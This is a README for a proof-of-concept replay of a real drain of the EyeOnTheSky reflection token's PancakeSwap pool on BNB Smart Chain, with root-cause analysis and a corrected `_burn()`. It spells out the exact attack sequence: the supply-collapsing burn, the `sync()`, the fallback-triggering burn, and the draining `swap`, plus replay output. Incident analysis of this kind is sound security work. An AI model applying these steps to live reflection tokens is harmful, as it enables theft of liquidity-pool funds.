# EyeOnTheSky-69k-PoC

>**Chain:** BNB Smart Chain
>
>**Root Cause:** reflection-token `_burn()` compares and subtracts a token-denominated amount against the account's reflection balance (`_rOwned`, ~1.36e53× larger) and decrements `_tTotal` without touching `_rTotal` — any dust holder can collapse total supply and move `balanceOf(pair)` at will

<img width="1226" height="383" alt="image" src="https://github.com/user-attachments/assets/f5e4c694-9385-4b2d-b744-c0c366074b68" />

---

## Summary

EyeOnTheSky (EOS, `0x6B9Fb752ac6b37C20E975B2f5fFB38806Be16a7E`) is a SafeMoon-style
reflection token: balances are stored as reflection shares (`_rOwned`) and converted to token
amounts by `_getRate()`. The EOS/WBNB PancakeSwap V2 pair
`0x8835E92544313ABdBd80d3Fcd09239c7ddFC4b36` held 681,556.43 EOS and 124.702548070145220572
WBNB before the attack.

In one transaction the attacker collapsed EOS `totalSupply` from 700,000 to 7,150.319 EOS with a
`burn(692,849,680,681,943,412,647,198)` call made from an account holding 0.066 EOS, called
`pair.sync()` while `balanceOf(pair)` was **1**, then called `burn(3)` to trigger the
`_getCurrentSupply()` fallback and rebound `balanceOf(pair)` to 6,821,335,301,070,826,993,102.
`pair.swap()` counted that phantom balance minus the reserve of 1 as a real EOS input and paid
out the pool's entire WBNB side.

- **Attack block:** 136,510,891 (BSC), transaction index 15
- **Fork block used by this PoC:** 136,510,889 (= attack block − 2; identical to the attack's parent block 136,510,890 for every account involved)
- **Tx hash:** `0xd5a678978cfece2a1a6d31696d2e92af4be6a0e57e29f12000d138296a8679fd`
- **Attacker EOA:** `0x0afCc6720f438907Ca3bEfc24df9036984AE7311`
- **Loss:** 124.702548070145220571 WBNB (≈ $68.6k at $550/BNB) paid out as native BNB
- **Net attacker gain after gas:** 124.702391345645220571 BNB
- **Capital required:** gas only — no flash loan, no borrowed tokens
- **Historical gas:** 1,567,245 × 0.1 gwei = 0.0001567245 BNB

## Root cause

`Token._burn()` (`Token.sol:658`, verified source in `evidence/Token_verified.sol`) mixes two units that
the reflection accounting keeps separate:

```solidity
function _burn(address _who, uint256 _value) internal {
    require(_value <= _rOwned[_who]);          // _value is a TOKEN amount (wei)
    _rOwned[_who] = _rOwned[_who].sub(_value); // ...subtracted from a REFLECTION share balance
    _tTotal = _tTotal.sub(_value);             // ...while _rTotal is never reduced
    emit Transfer(_who, address(0), _value);
}
```

<img width="885" height="244" alt="image" src="https://github.com/user-attachments/assets/6db13b2f-2f81-422d-b40f-37f12ea5ff62" />


- `_rOwned` is scaled by `_getRate()` (~1.358e53 at the fork block), so the `require` accepts
  token amounts up to the account's *share* balance — ~1.36e53 times more than the account
  actually owns. A holder of 0.066 EOS can burn trillions of EOS.
- Reducing `_tTotal` while `_rTotal` stays constant inflates `rate = rSupply / tSupply`, which
  deflates `balanceOf()` for every non-excluded account — including the AMM pair.
- `pair.sync()` is permissionless and trusts `balanceOf(pair)`, so the manipulated value becomes
  the pair's reserve. A second burn overflows the excluded balance out of `_getCurrentSupply()`'s
  inputs, the guard returns `(_rTotal, _tTotal)`, and `balanceOf(pair)` rebounds 100× lower than
  its true 681,556 EOS.

<img width="1184" height="262" alt="image" src="https://github.com/user-attachments/assets/2bbe30c5-935f-426f-98a7-64760a05e5d6" />


The correct burn must move reflection units (`rValue = _value × rate`), update both `_rOwned`
and `_rTotal`, and validate against `balanceOf(_who)` — see the remediation section of
[WRITEUP.md](./WRITEUP.md).

Exploit TX: [View transaction on Phalcon](https://app.blocksec.com/phalcon/explorer/tx/bsc/0xd5a678978cfece2a1a6d31696d2e92af4be6a0e57e29f12000d138296a8679fd)

## 1. The reflection accounting model

EOS follows the SafeMoon design. Token amounts and reflection shares are separate ledgers:

```solidity
uint256 private _rTotal;                      // total reflection shares
uint256 private _tTotal;                      // total token supply (wei)
mapping(address => uint256) private _rOwned;  // shares of non-excluded accounts
mapping(address => uint256) private _tOwned;  // token balance of excluded accounts
mapping(address => bool)    private _isExcluded;
address[] private _excluded;
```

The conversion is a single rate:

```solidity
function balanceOf(address account) public view returns (uint256) {
    if (_isExcluded[account]) return _tOwned[account];
    return tokenFromReflection(_rOwned[account]);       // _rOwned / _getRate()
}

function _getRate() private view returns (uint256) {
    (uint256 rSupply, uint256 tSupply) = _getCurrentSupply();
    return rSupply.div(tSupply);
}

function _getCurrentSupply() private view returns (uint256, uint256) {
    uint256 rSupply = _rTotal;
    uint256 tSupply = _tTotal;
    for (uint256 i = 0; i < _excluded.length; i++) {
        if (_rOwned[_excluded[i]] > rSupply || _tOwned[_excluded[i]] > tSupply)
            return (_rTotal, _tTotal);                   // fallback if the ledger looks inconsistent
        rSupply = rSupply.sub(_rOwned[_excluded[i]]);
        tSupply = tSupply.sub(_tOwned[_excluded[i]]);
    }
    if (rSupply < _rTotal.div(_tTotal)) return (_rTotal, _tTotal);
    return (rSupply, tSupply);
}
```

The holder set is split in two:

- **non-excluded** accounts are represented only by `_rOwned`; their token balance is
  `_rOwned / rate`. The pair is a non-excluded account.
- **excluded** accounts (the token owner and the `0x4469…` fee/reserve account) are represented
  only by `_tOwned`; their shares are subtracted from `rSupply`/`tSupply` before the division.

At the fork block 136,510,889:

| Variable | Value |
|---|---|
| `_tTotal` | 700,000,000,000,000,000,000,000 |
| `_rTotal` | 97052930139663314794969851527710815928159928936148161262299343080014953834074 |
| `_excluded[1]` `_tOwned` | 7,150,319,318,056,587,352,800 |
| `_excluded[1]` `_rOwned` | 2931219161526958435163158155744822273671419163695886323943876456787971638770 |
| `rSupply` | 94121710978136356359806693371965993654488509772452274938355466623226982195304 |
| `tSupply` | 692,849,680,681,943,412,647,200 |
| rate | 135,847,231,517,082,077,169,139,310,485,559,163,157,543,719,403,432,974 |
| pair `_rOwned` | 92587554343514552405160245075315978998762343861112005444651170780880140151366 |
| pair `balanceOf` | 681,556,431,511,614,227,095,644 wei |
| helper `_rOwned` | 9028804836188479345320639157870078520188953434386961657062659491698432 |
| helper `balanceOf` | 66,462,928,506,961,545 wei |

The two-excluded-account layout is the second accident that makes the attack work: the
`0x4469…` account holds about 1.02 % of supply. When the attacker collapses `_tTotal` below that
`_tOwned` value, `_getCurrentSupply()` takes the fallback branch.

## 2. Root cause: `_burn()` mixes token amounts and reflection shares

`Token.sol:658` (verified source in `Token_verified.sol`):

```solidity
function _burn(address _who, uint256 _value) internal {
    require(_value <= _rOwned[_who]);
    _rOwned[_who] = _rOwned[_who].sub(_value);
    _tTotal = _tTotal.sub(_value);
    emit Transfer(_who, address(0), _value);
}
```

Three independent errors share one root cause — the function treats a token amount as if it were
a share amount:

1. **Wrong balance check.** `_value` is in token wei; `_rOwned[_who]` is in shares, scaled by
   `rate ≈ 1.358e53`. The `require` therefore accepts a burn up to ~1.36e53 times the caller's
   real balance. The helper's 0.066 EOS (66,462,928,506,961,545 wei) has
   `_rOwned = 9.0288e69`, so the check allowed a 692,849.68 EOS burn — more than the entire
   supply of every other holder combined.
2. **Wrong share debit.** `_rOwned[_who] -= _value` removes token wei from a share balance. In
   share terms this is a debit of `_value / rate`, i.e. almost nothing. The burner keeps almost
   all of its shares and is not economically burned at all.
3. **Supply update without the share counter.** `_tTotal` is decremented by `_value`, but
   `_rTotal` is left untouched. `rate = rSupply / tSupply` therefore jumps by the same factor as
   the supply collapse, and every non-excluded holder's `balanceOf()` falls with it.

The practical bound on `_value` is `_tTotal` (SafeMath would otherwise revert). The attacker
burned 692,849,680,681,943,412,647,198 wei, leaving exactly
`7,150,319,318,056,587,352,802` wei — the excluded account's balance plus 2 wei.

A correct burn moves shares, not token units, and updates both counters:

```solidity
function _burn(address who, uint256 value) internal {
    require(value <= balanceOf(who), "burn exceeds balance");
    if (_isExcluded[who]) {
        _tOwned[who] = _tOwned[who].sub(value);   // excluded: only the token ledger
    } else {
        uint256 rValue = value.mul(_getRate());
        _rOwned[who] = _rOwned[who].sub(rValue);
        _rTotal = _rTotal.sub(rValue);            // keep rSupply/tSupply (the rate) consistent
    }
    _tTotal = _tTotal.sub(value);
    emit Transfer(who, address(0), value);
}
```

For a non-excluded holder, `rSupply` and `tSupply` both fall by `rValue` and `value`, so the rate
is unchanged and the burner — not every holder — pays. For an excluded holder, both `_tTotal` and
`_tOwned[who]` fall by `value`, so `tSupply = _tTotal − Σ _tOwned[excluded]` is unchanged as well.

## 3. Phase 1 — supply collapse and `balanceOf(pair) → 1`

`helper.bead4df7([EOS.burn(692849680681943412647198)])` executes:

```text
require(692,849,680,681,943,412,647,198 <= 9,028,804,836,188,479,345,320,639,157,870,078,520,188,953,434,386,961,657,062,659,491,698,432)  ✓

_rOwned[helper] = 9,028,804,836,188,479,345,320,639,157,870,078,520,188,953,434,386,961,657,062,659,491,698,432
                − 692,849,680,681,943,412,647,198                       (negligible)
_tTotal         = 700,000,000,000,000,000,000,000
                − 692,849,680,681,943,412,647,198
                = 7,150,319,318,056,587,352,802
```

`_getCurrentSupply()` then computes, before the second burn:

```text
rSupply = _rTotal − _excluded[0].r − _excluded[1].r
        = 94,121,710,978,136,356,359,806,693,371,965,993,654,488,509,772,452,274,938,355,466,623,226,982,195,304
tSupply = _tTotal − _excluded[0].t − _excluded[1].t
        = 7,150,319,318,056,587,352,802 − 7,150,319,318,056,587,352,800
        = 2

rate    = rSupply / tSupply
        = 47,060,855,489,068,178,179,903,346,685,982,996,827,244,254,886,226,137,469,177,733,311,613,491,097,652
```

The pair's balance is now:

```text
balanceOf(pair) = 92,587,554,343,514,552,405,160,245,075,315,978,998,762,343,861,112,005,444,651,170,780,880,140,151,366
                /  47,060,855,489,068,178,179,903,346,685,982,996,827,244,254,886,226,137,469,177,733,311,613,491,097,652
                = 1        (integer division of 1.967…)
```

The pair's raw EOS balance is still 681,556.431511614227095644 EOS — nothing left the pair. Only
the token's internal accounting changed.

`pair.sync()` is permissionless and reads `balanceOf(token0)`/`balanceOf(token1)`. It writes:

```text
reserve0 = 1
reserve1 = 124,702,548,070,145,220,572   (the pair's WBNB balance)
```

The 1-wei reserve is the setup for phase 3.

## 4. Phase 2 — the `_getCurrentSupply()` fallback and the rebound

`helper.bead4df7([EOS.burn(3)])` executes:

```text
_tTotal = 7,150,319,318,056,587,352,802 − 3 = 7,150,319,318,056,587,352,799
```

`_getCurrentSupply()` walks the excluded list. For `0x4469…`, the check runs **before** any
subtraction:

```text
_tOwned[0x4469…] = 7,150,319,318,056,587,352,800
tSupply          = 7,150,319,318,056,587,352,799
_tOwned > tSupply  →  return (_rTotal, _tTotal)
```

So the function does not underflow; the guard detects that the excluded ledger no longer fits
inside the total supply and falls back to the raw counters. The new rate is:

```text
rate = _rTotal / _tTotal
     = 97,052,930,139,663,314,794,969,851,527,710,815,928,159,928,936,148,161,262,299,343,080,014,953,834,074
     /  7,150,319,318,056,587,352,799
     = 13,573,230,204,499,692,474,960,009,123,377,620,940,323,871,110,995,992,059
```

That is ≈ 100× the original rate (the supply fell by ≈ 98× while `_rTotal` did not move), so the
pair's balance becomes:

```text
balanceOf(pair) = 92,587,554,343,514,552,405,160,245,075,315,978,998,762,343,861,112,005,444,651,170,780,880,140,151,366
                /  13,573,230,204,499,692,474,960,009,123,377,620,940,323,871,110,995,992,059
                = 6,821,335,301,070,826,993,102
```

The stored reserve is still 1. The difference between the pair's `balanceOf` and its reserve —
6,821,335,301,070,826,993,101 wei — is now **phantom EOS** that the pair believes was deposited.

## 5. Phase 3 — `swap()` converts phantom EOS into real WBNB

PancakeSwap V2 `swap(amount0Out, amount1Out, to, data)`:

```solidity
uint256 balance0 = IERC20(token0).balanceOf(address(this));
uint256 balance1 = IERC20(token1).balanceOf(address(this));
uint256 amount0In = balance0 > reserve0 - amount0Out ? balance0 - (reserve0 - amount0Out) : 0;
uint256 amount1In = balance1 > reserve1 - amount1Out ? balance1 - (reserve1 - amount1Out) : 0;
require(amount0In > 0 || amount1In > 0);
uint256 balance0Adjusted = balance0.mul(1000).sub(amount0In.mul(3));
uint256 balance1Adjusted = balance1.mul(1000).sub(amount1In.mul(3));
require(balance0Adjusted.mul(balance1Adjusted) >= uint256(reserve0).mul(reserve1).mul(1000**2));
```

The attacker calls `swap(0, 124702548070145220571, child, "")`:

| Variable | Value |
|---|---|
| `reserve0`, `reserve1` | 1, 124,702,548,070,145,220,572 |
| `amount1Out` | 124,702,548,070,145,220,571 |
| `balance0` (EOS) | 6,821,335,301,070,826,993,102 |
| `balance1` (WBNB) after transfer | 1 |
| `amount0In` | 6,821,335,301,070,826,993,101 (phantom) |
| `amount1In` | 0 |
| K check | `(balance0·1000 − amount0In·3) · (1·1000) ≥ 1 · 124,702,548,070,145,220,572 · 1000²` → passes with an enormous margin |

The pair treats the phantom balance as a real EOS deposit, transfers
124,702,548,070,145,220,571 WBNB to the child, and updates its reserves to
`(6,821,335,301,070,826,993,102, 1)`. The child calls `WBNB.withdraw` to unwrap the WBNB into
native BNB, forwards it to the attacker EOA via `receive()`, and self-destructs.

The 13 logs of the transaction follow exactly that sequence: two EOS `Transfer` burns, helper
batch events, `Sync(1, 124702548070145220572)`, `Sync(6821335301070826993102, 1)`, the WBNB
`Transfer` to the child, `Swap(sender=child, amount0In=6821335301070826993101, amount1In=0,
amount0Out=0, amount1Out=124702548070145220571, to=child)`, the WBNB `Withdrawal`, and the child's
`Executed` event.

## 6. The attack contract and its helpers

The transaction input is a contract creation, 5,746 bytes: 5,714 bytes of creation code plus one
32-byte constructor argument — the payout address `0x0afCc…` padded to 32 bytes. The constructor:

1. deploys the child executor `0xA69f…` (4,926-byte runtime), and
2. calls `run()` on it in the same transaction.

`run()` reads the token/pair state, performs the two `burn` batches through the helper, calls
`sync`, performs the drain `swap`, unwraps WBNB, forwards the BNB to its constructor-supplied
owner, and lets the outer contract destroy the child.

At the fork block, the helper `0xC716…` is an EOA carrying an EIP-7702 delegation designator:

```text
code = 0xef0100 || 0x360033ba9ce13bfdef3b007bc346433d56e22d2e
```

Calls are resolved against the delegate, whose `bead4df7(bytes,bytes)` entrypoint is a batch
executor: the trace decodes the calldata as a one-element batch of
`EOS.burn(uint256)` (`0x42966c68`) calls — first with 692,849,680,681,943,412,647,198 and then
with 3. The helper's pre-existing EOS dust (0.066 EOS) is what makes the `require` pass; the
burner never needs to acquire EOS.

## 7. No flash loan

The trace contains no lending protocol, no `flash`/`borrow` call, no debt, and no repayment.
Before the transaction the attacker holds 0 EOS, 0 WBNB, and 0.0984 BNB of gas money; the helper
holds 0.066 EOS. The only value the attacker spends is gas:

```text
1,567,245 gas × 0.1 gwei = 156,724,500,000,000 wei = 0.0001567245 BNB
```

The manipulated `balanceOf` is produced entirely inside the token's accounting; there is no
capital-intensive price move to finance. A flash loan is neither used nor needed.

## Crafted calldata

The transaction is a contract creation with 5,746 bytes of input: 5,714 bytes of creation code
plus one 32-byte constructor argument — the payout address `0x0afCc…`. The creation code
deploys a 4,926-byte child executor and calls `run()` in the same transaction.

| Step | Call | Value / effect |
|---|---|---|
| 1 | `CREATE` from `0x0afCc…` (nonce 0) | attack contract `0x3D2F7ab391860277F4d74FE8C9f7AdA68701042b` |
| 2 | constructor `CREATE` | child executor `0xA69f137aa810F1872C1a5BcD0B0CaC8560fdD371`, then `run()` |
| 3 | `0xC716….bead4df7([EOS.burn(692849680681943412647198)])` | `_tTotal` 7.00e23 → 7,150,319,318,056,587,352,802; `balanceOf(pair)` → 1 |
| 4 | `pair.sync()` | reserves `(1 EOS, 124,702,548,070,145,220,572 WBNB)` |
| 5 | `0xC716….bead4df7([EOS.burn(3)])` | `_tTotal` → 7,150,319,318,056,587,352,799; excluded `_tOwned` now exceeds `tSupply`; `_getCurrentSupply()` falls back to `(_rTotal, _tTotal)`; `balanceOf(pair)` → 6,821,335,301,070,826,993,102 |
| 6 | `pair.swap(0, 124702548070145220571, child, "")` | `amount0In = 6,821,335,301,070,826,993,101` is phantom (no EOS moved); WBNB paid to the child |
| 7 | `WBNB.withdraw(124702548070145220571)` | BNB sent to the child, forwarded to `0x0afCc…` |
| 8 | `child.destroy()` | `SELFDESTRUCT`, no code left behind |

The batch entrypoint on the helper is `bead4df7(bytes,bytes)`: at the fork block `0xC716…` is an
EOA carrying an EIP-7702 delegation designator (`0xef0100 || 0x360033ba9ce13bfdef3b007bc346433d56e22d2e`)
whose delegate executes the `burn` calls.

### Addresses

| Role | Address |
|---|---|
| Attacker EOA | `0x0afCc6720f438907Ca3bEfc24df9036984AE7311` |
| Attack contract (tx `to`) | `0x3D2F7ab391860277F4d74FE8C9f7AdA68701042b` |
| Child executor | `0xA69f137aa810F1872C1a5BcD0B0CaC8560fdD371` |
| Burn helper (EIP-7702 EOA) | `0xC716052513EE76914F63d1cB983C881b6f6090a7` |
| Helper delegate | `0x360033ba9ce13bfdef3b007bc346433d56e22d2e` |
| EOS token | `0x6B9Fb752ac6b37C20E975B2f5fFB38806Be16a7E` |
| PancakeSwap V2 pair (EOS/WBNB) | `0x8835E92544313ABdBd80d3Fcd09239c7ddFC4b36` |
| WBNB | `0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c` |
| Excluded EOS account | `0x44691b3FfA835C9bDc5C904383fa83DaA824E996` |

### Pair state at fork block 136,510,889

```text
EOS totalSupply                    700000000000000000000000
_rTotal                          97052930139663314794969851527710815928159928936148161262299343080014953834074
excluded[1] _tOwned                 7150319318056587352800
excluded[1] _rOwned                 2931219161526958435163158155744822273671419163695886323943876456787971638770
rSupply                            94121710978136356359806693371965993654488509772452274938355466623226982195304
tSupply                             692849680681943412647200
rate                                135847231517082077169139310485559163157543719403432974
pair balanceOf(EOS)                 681556431511614227095644
pair getReserves()                  (681556431511614227095644, 124702548070145220572)
pair WBNB balance                   124702548070145220572
helper EOS dust                     66462928506961545
attacker EOA BNB                     98400580700000000 (gas money) / nonce 0
```

**Output:**

```text
=== STATE (fork block 136510889 = attack block 136510891 - 2)
                                                  BEFORE                           AFTER
EOS totalSupply                 700000000000000000000000          7150319318056587352799
pair reserve0 (EOS)             681556431511614227095644          6821335301070826993102
pair reserve1 (WBNB)               124702548070145220572                               1
pair EOS balanceOf              681556431511614227095644          6821335301070826993102
pair WBNB balanceOf                124702548070145220572                               1
attacker EOA BNB (wei)                 98400580700000000           124800948650845220571
attacker EOA WBNB                                      0                               0
helper EOS (dust)                      66462928506961545                 665192050835129

tx            <hash>  status success  type 0  gasUsed 1569745  logs 13
contract      <address> (self-destructed, code empty)
payout        loot credited to 0x0afCc6720f438907Ca3bEfc24df9036984AE7311

=== ATTACKER ECONOMICS
loot received                 124702548070145220571 wei  124.702548070145220571 BNB
gas paid (historical)               156724500000000 wei  0.000156724500000000 BNB
NET GAIN                      124702391345645220571 wei  124.702391345645220571 BNB
attacker final balance        124800791926345220571 wei  124.800791926345220571 BNB
```

<img width="1192" height="416" alt="image" src="https://github.com/user-attachments/assets/2a5c3cb0-a0be-47a2-9f34-50caad7f07d9" />

The replay executes 1,569,745 gas vs 1,567,245 historically: the payout EOA is cold in the
replay while on-chain it was `tx.origin` (warm), a fixed +2,500. All call frames and all 13 logs
are identical; the net gain uses the historical gas. The full reasoning, arithmetic and
gas-fidelity proof are in [WRITEUP.md](./WRITEUP.md).

Historical trace: [attack_trace.coffee](./attack_trace.coffee).

---

>
>Company : https://blockraider.io/
>
>Community : https://discord.gg/Vqqt7jyRr7
>
>Disclosure : https://t.me/blockraider_alerts_bot

<img width="161" height="51" alt="blockraider" src="https://github.com/user-attachments/assets/dc86222a-b5fb-49e8-9a9d-350973b7521d" />
